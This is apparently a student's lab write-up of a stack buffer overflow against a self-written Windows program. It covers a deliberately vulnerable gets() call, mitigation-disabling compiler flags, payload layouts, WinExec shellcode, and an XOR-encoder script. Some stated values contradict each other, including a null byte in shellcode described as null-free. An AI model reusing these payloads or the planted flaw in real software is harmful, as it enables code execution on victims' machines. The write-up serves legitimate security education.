# Stack-Based Buffer Overflow Exploit

End-to-end exploitation of a deliberately vulnerable 32-bit Windows executable — from writing exploitable code and disabling mitigations, through cyclic-pattern offset identification and EIP control, to bad-character analysis, JMP ESP gadget selection, and final shellcode execution. An extension demonstrates runtime XOR decoding to open an arbitrary URL via `WinExec`, bypassing null-byte and newline bad-character constraints.

> **Scope:** Self-written vulnerable target, isolated lab machine. No external systems were targeted. All techniques are standard security research methodology.

---

## Table of Contents

- [Overview](#overview)
- [Phase 1 — Writing Exploitable Code](#phase-1--writing-exploitable-code)
- [Phase 2 — Disabling Mitigations](#phase-2--disabling-mitigations)
- [Phase 3 — Stack Analysis in x32dbg](#phase-3--stack-analysis-in-x32dbg)
- [Phase 4 — Offset Identification via Cyclic Pattern](#phase-4--offset-identification-via-cyclic-pattern)
- [Phase 5 — EIP Control Confirmation](#phase-5--eip-control-confirmation)
- [Phase 6 — JMP ESP Gadget](#phase-6--jmp-esp-gadget)
- [Phase 7 — Bad Character Analysis](#phase-7--bad-character-analysis)
- [Phase 8 — Shellcode & Final Exploit](#phase-8--shellcode--final-exploit)
- [Extension — Arbitrary URL via XOR-Encoded WinExec Shellcode](#extension--arbitrary-url-via-xor-encoded-winexec-shellcode)
- [Scripts](#scripts)
- [Limitations & Real-World Considerations](#limitations--real-world-considerations)

---

## Overview

Classic stack-based buffer overflow exploitation follows a fixed sequence of steps regardless of the target:

```
Vulnerable code → Disable mitigations → Identify overflow offset
      → Control EIP → Find JMP ESP gadget → Identify bad characters
            → Write shellcode → Exploit
```

Each step is documented here with exact values, register states, and tooling from the actual exploitation run.

---

## Phase 1 — Writing Exploitable Code

A minimal C++ program was written using `gets()` — an inherently unsafe standard library function that performs no bounds checking on its destination buffer:

```cpp
#include <iostream>
#include <cstring>
using namespace std;

void ExploitableFunc() {
    char rekt[505];
    cout << "Enter Input: ";
    gets(rekt);           // unsafe — reads until newline, no length limit
    cout << "Input Successful!";
}

int main() {
    ExploitableFunc();
    return 0;
}
```

Any input longer than 505 characters will overflow the buffer and corrupt adjacent stack memory, including the saved base pointer (EBP) and the return address.

---

## Phase 2 — Disabling Mitigations

The binary was compiled as **32-bit** (x86) — simpler to exploit than x64 due to the calling convention and the absence of 64-bit guard pages:

```bash
g++ BCSF24M033_VulnerableProgram.cpp -o vulnerable.exe \
    -m32 \
    -fno-stack-protector \   # disables stack canary
    -no-pie \                # disables Position Independent Executable
    -Wl,--disable-dynamicbase \  # disables ASLR (DLL Characteristics → 0)
    -Wl,--disable-nxcompat      # disables DEP/NX (allows stack execution)
```

Verified in PE-Bear:
- `Machine`: `0x14C` (Intel 386 — 32-bit confirmed)
- `DLL Characteristics`: `0x0000` (all protection flags cleared — no ASLR, no DEP)

Without these flags, modern compilers would silently protect the binary and the overflow would either crash cleanly without EIP control or be blocked entirely.

---

## Phase 3 — Stack Analysis in x32dbg

The compiled `vulnerable.exe` was opened in x32dbg and a breakpoint was set just before the `gets()` call to inspect the stack frame in its pre-input state.

**Relevant disassembly observations:**

```asm
00401510    push ebp
00401511    mov  ebp, esp
00401513    sub  esp, 218h        ; compiler reserved 0x218 = 536 bytes for locals
...
0040152D    lea  eax, [ebp-201h]  ; buffer address = EBP - 0x201 = EBP - 513
00401533    push eax
00401534    call <JMP.&gets>      ; the vulnerable call
```

**Register state at breakpoint:**

| Register | Value | Meaning |
|---|---|---|
| `EBP` | `0x0131FF74` | Base of current stack frame. Saved EBP at `[EBP]`; return address at `[EBP+4]` |
| `ESP` | `0x0131FDB4` | Stack top. Local variables live between ESP and EBP |
| `EIP` | `0x7730AD9C` | Current instruction (inside `ntdll` — waiting for input) |

**Theoretical offset calculation:**

```
Buffer base:   EBP - 0x201 = EBP - 513
Return address: EBP + 4
Distance:      (EBP + 4) - (EBP - 513) = 517 bytes
```

This was a theoretical prediction — confirmed precisely by cyclic pattern in Phase 4.

---

## Phase 4 — Offset Identification via Cyclic Pattern

A cyclic (de Bruijn) pattern was generated and fed to the program. The pattern has the property that any 4-byte subsequence appears exactly once, allowing the exact overwrite position to be determined from the value in EIP after the crash.

After sending the pattern, x32dbg showed:

```
EIP = 0x72413272
```

Decoded from little-endian hex: `72 41 32 72` = `r A 2 r`

Python offset calculation:

```python
s = "Aa0Aa1Aa2Aa3..."  # full cyclic pattern
target = "r2Ar"
offset = s.find(target)
print("OFFSET:", offset)
# OFFSET: 517
```

**Exact offset: 517 bytes** — matching the theoretical prediction from Phase 3.

---

## Phase 5 — EIP Control Confirmation

With the offset known, a crafted payload of 517 `A`s followed by 4 `B`s was sent:

```python
payload = b"A" * 517 + b"BBBB"
```

x32dbg confirmed:

```
EIP = 0x42424242   # hex for "BBBB"
```

The return address was overwritten precisely at offset 517. The stack window showed the `B` bytes at exactly the correct position. **Arbitrary EIP control confirmed.**

---

## Phase 6 — JMP ESP Gadget

After overwriting EIP, execution continues at whatever address is placed at offset 517. The goal is to redirect to attacker-controlled data — specifically the shellcode sitting on the stack just past the return address (at `ESP`).

The instruction `JMP ESP` (opcodes `FF E4`) achieves this: it transfers control to whatever ESP currently points to.

Search in x32dbg (Ctrl+B → search for `FF E4`):

```
Address:   0x766299FD   (found in msvcrt.dll)
```

Converted to little-endian for embedding in payload: `\xFD\x99\x62\x76`

**Payload structure at this stage:**

```
[A × 517] + [\xFD\x99\x62\x76] + [CCCC]
             ^^^^^^^^^^^^^^^^^^^
             JMP ESP gadget address
```

Verified in x32dbg:
- `EIP` redirected to `0x76623F41` (JMP ESP instruction)
- `ESP` pointed to `43434343` ("CCCC") — shellcode will go here

---

## Phase 7 — Bad Character Analysis

Certain byte values cause `gets()` to truncate or corrupt the input before it reaches the stack. These **bad characters** must be excluded from the shellcode.

A test payload was constructed containing every byte from `0x01` to `0xFF`:

```python
badchars = bytes(range(1, 256))
payload  = b"A" * 517 + jmp_esp + badchars + b"\n"
```

Inspecting x32dbg's memory dump after the crash:

```
Expected sequence: ... 08 09 0A 0B ...
Actual sequence:   ... 08 09 00 ...    ← 0A missing, sequence broken
```

**Bad character identified: `0x0A`** (ASCII newline — `gets()` treats it as the input terminator and stops reading, truncating any subsequent bytes)

`0x00` (null byte) is also universally bad for string-based input functions.

**Final bad characters: `{0x00, 0x0A}`**

---

## Phase 8 — Shellcode & Final Exploit

Since `msfvenom` was unavailable on the test machine (Windows 11, no Kali access at that point), a minimal custom shellcode was written in Python that calls `WinExec("calc.exe", 1)` directly.

### Shellcode Design

`WinExec` address obtained from x32dbg's Symbols tab (kernel32.dll → search "WinExec"):

```
WinExec address: 0x760348F0
```

Verified: no `0x00` or `0x0A` bytes in this address — safe to embed directly.

The shellcode pushes `"calc.exe"` onto the stack in 4-byte chunks (reverse order, little-endian), then calls `WinExec`:

```asm
; Push "calc.exe\0" in reverse 4-byte chunks
push 0x00657865          ; "exe\0"
push 0x2e636c61          ; "alc."
push 0x63                ; "c"
mov  ecx, esp            ; ECX = pointer to "calc.exe"
xor  edx, edx            ; EDX = 0 (uCmdShow = SW_HIDE... or 1 for SW_SHOW)
inc  edx
push ecx
mov  eax, 0x760348F0     ; WinExec address
call eax
```

**Full shellcode: 20 bytes.** No `0x00` or `0x0A` bytes — clean against both bad characters.

### Final Payload Structure

```
[A × 517]  +  [JMP ESP (4 bytes)]  +  [NOP sled × 32]  +  [shellcode]
              \xFD\x99\x62\x76       \x90 × 32           20 bytes
```

The NOP sled (`\x90` — no-operation instruction) provides a landing zone so that minor variations in ESP position still slide execution into the shellcode.

### Result

```
[+] Shellcode clean! 20 bytes — no 0x00 or 0x0A
[+] Launching exploit...
Enter Input: Input Successful!
```

Windows Calculator opened. Exploit complete.

---

## Extension — Arbitrary URL via XOR-Encoded WinExec Shellcode

The shellcode was extended to open an arbitrary URL instead of `calc.exe`. The command string was:

```
cmd /c start https://codeforces.com/profile/Ahmad-Skeptical
```

**Problem:** This string is 59 bytes. When split into 4-byte chunks and pushed onto the stack, several chunks require padding null bytes (`0x00`) — a bad character that would corrupt the payload.

**Solution:** XOR encode the null-containing chunks with a key that avoids `0x00` and `0x0A`, and emit a short inline decoder stub before the PUSH sequence:

```python
for chunk in chunks:
    has_null = 0x00 in chunk
    has_bad  = 0x0a in chunk

    if not has_null and not has_bad:
        push_instructions += b"\x68" + chunk   # direct PUSH
    else:
        # Find XOR key that eliminates bad bytes from encoded chunk
        for key in range(1, 256):
            if key == 0x0a:
                continue
            enc = bytes([b ^ key for b in chunk])
            if 0x00 not in enc and 0x0a not in enc:
                break
        # Emit: MOV EBX, encoded_chunk; XOR EBX, key_dword; PUSH EBX
        key_dword = key | (key << 8) | (key << 16) | (key << 24)
        push_instructions += b"\xbb" + bytes([b ^ key for b in chunk])
        push_instructions += b"\x35" + struct.pack("<I", key_dword)
        push_instructions += b"\x50"
```

Final shellcode: **93 bytes**, no `0x00` or `0x0A` bytes.

```
[+] Shellcode clean! 93 bytes — no 0x00 or 0x0A
[+] Command: cmd /c start https://codeforces.com/profile/Ahmad-Skeptical
[+] Launching exploit...
```

The Codeforces profile page opened in the default browser — demonstrating that `WinExec` can execute any shell command, not just executables, and that per-chunk XOR encoding is a practical technique for removing bad characters from string-heavy payloads.

---

## Scripts

| Script | Description |
|---|---|
| `FindOffset.py` | Cyclic pattern offset finder — input the 4 bytes EIP was overwritten with, outputs the exact offset |
| `BCSF24M033_Payload.py` | Full exploit script — calc.exe payload with NOP sled (Phase 8) |
| `BCSF24M033_URLPayload.py` | Extended exploit — arbitrary URL via XOR-encoded WinExec shellcode (Extension) |

---

## Limitations & Real-World Considerations

**ASLR is disabled.** The `WinExec` address (`0x760348F0`) and the `JMP ESP` gadget address (`0x766299FD`) are hardcoded. On a real system with ASLR enabled, `kernel32.dll` and `msvcrt.dll` load at randomised base addresses every run — these addresses are invalid.

A portable exploit would:
1. **Resolve `WinExec` dynamically via PEB walk** — traverse the Process Environment Block at runtime to locate `kernel32.dll` in the loader's module list, then resolve the export by hashing names with the **ROR-13** algorithm. `msfvenom` payloads do this automatically.
2. **Use a `JMP ESP` gadget from a non-ASLR DLL** — find a DLL on the target system compiled without `DYNAMICBASE`, whose load address is fixed across all runs. This is the classic ROP-gadget selection criterion in real-world 32-bit exploits.

**DEP/NX is disabled.** The stack is marked executable (`--disable-nxcompat`). On a real target with DEP enabled, placing shellcode on the stack and jumping to it would trigger a hardware exception. Bypassing DEP requires a **ROP chain**: a sequence of gadgets ending in `ret` that calls `VirtualProtect` or `VirtualAlloc` to mark a memory region executable before jumping to shellcode. This is the standard DEP bypass technique.

**Stack canary is disabled.** Modern compilers insert a random canary value between local variables and the saved EBP/return address. Overwriting the return address also overwrites the canary, which is checked on function return — a changed canary triggers program termination. Bypassing canaries typically requires a separate information leak vulnerability to read the canary value before constructing the payload.

**`gets()` is never used in real software.** It was removed from the C11 standard entirely. Real-world buffer overflows occur in less obvious places — `strcpy`, `sprintf`, fixed-size `recv` buffers, or format string vulnerabilities. The exploitation technique is identical; finding the vulnerability is the harder part.
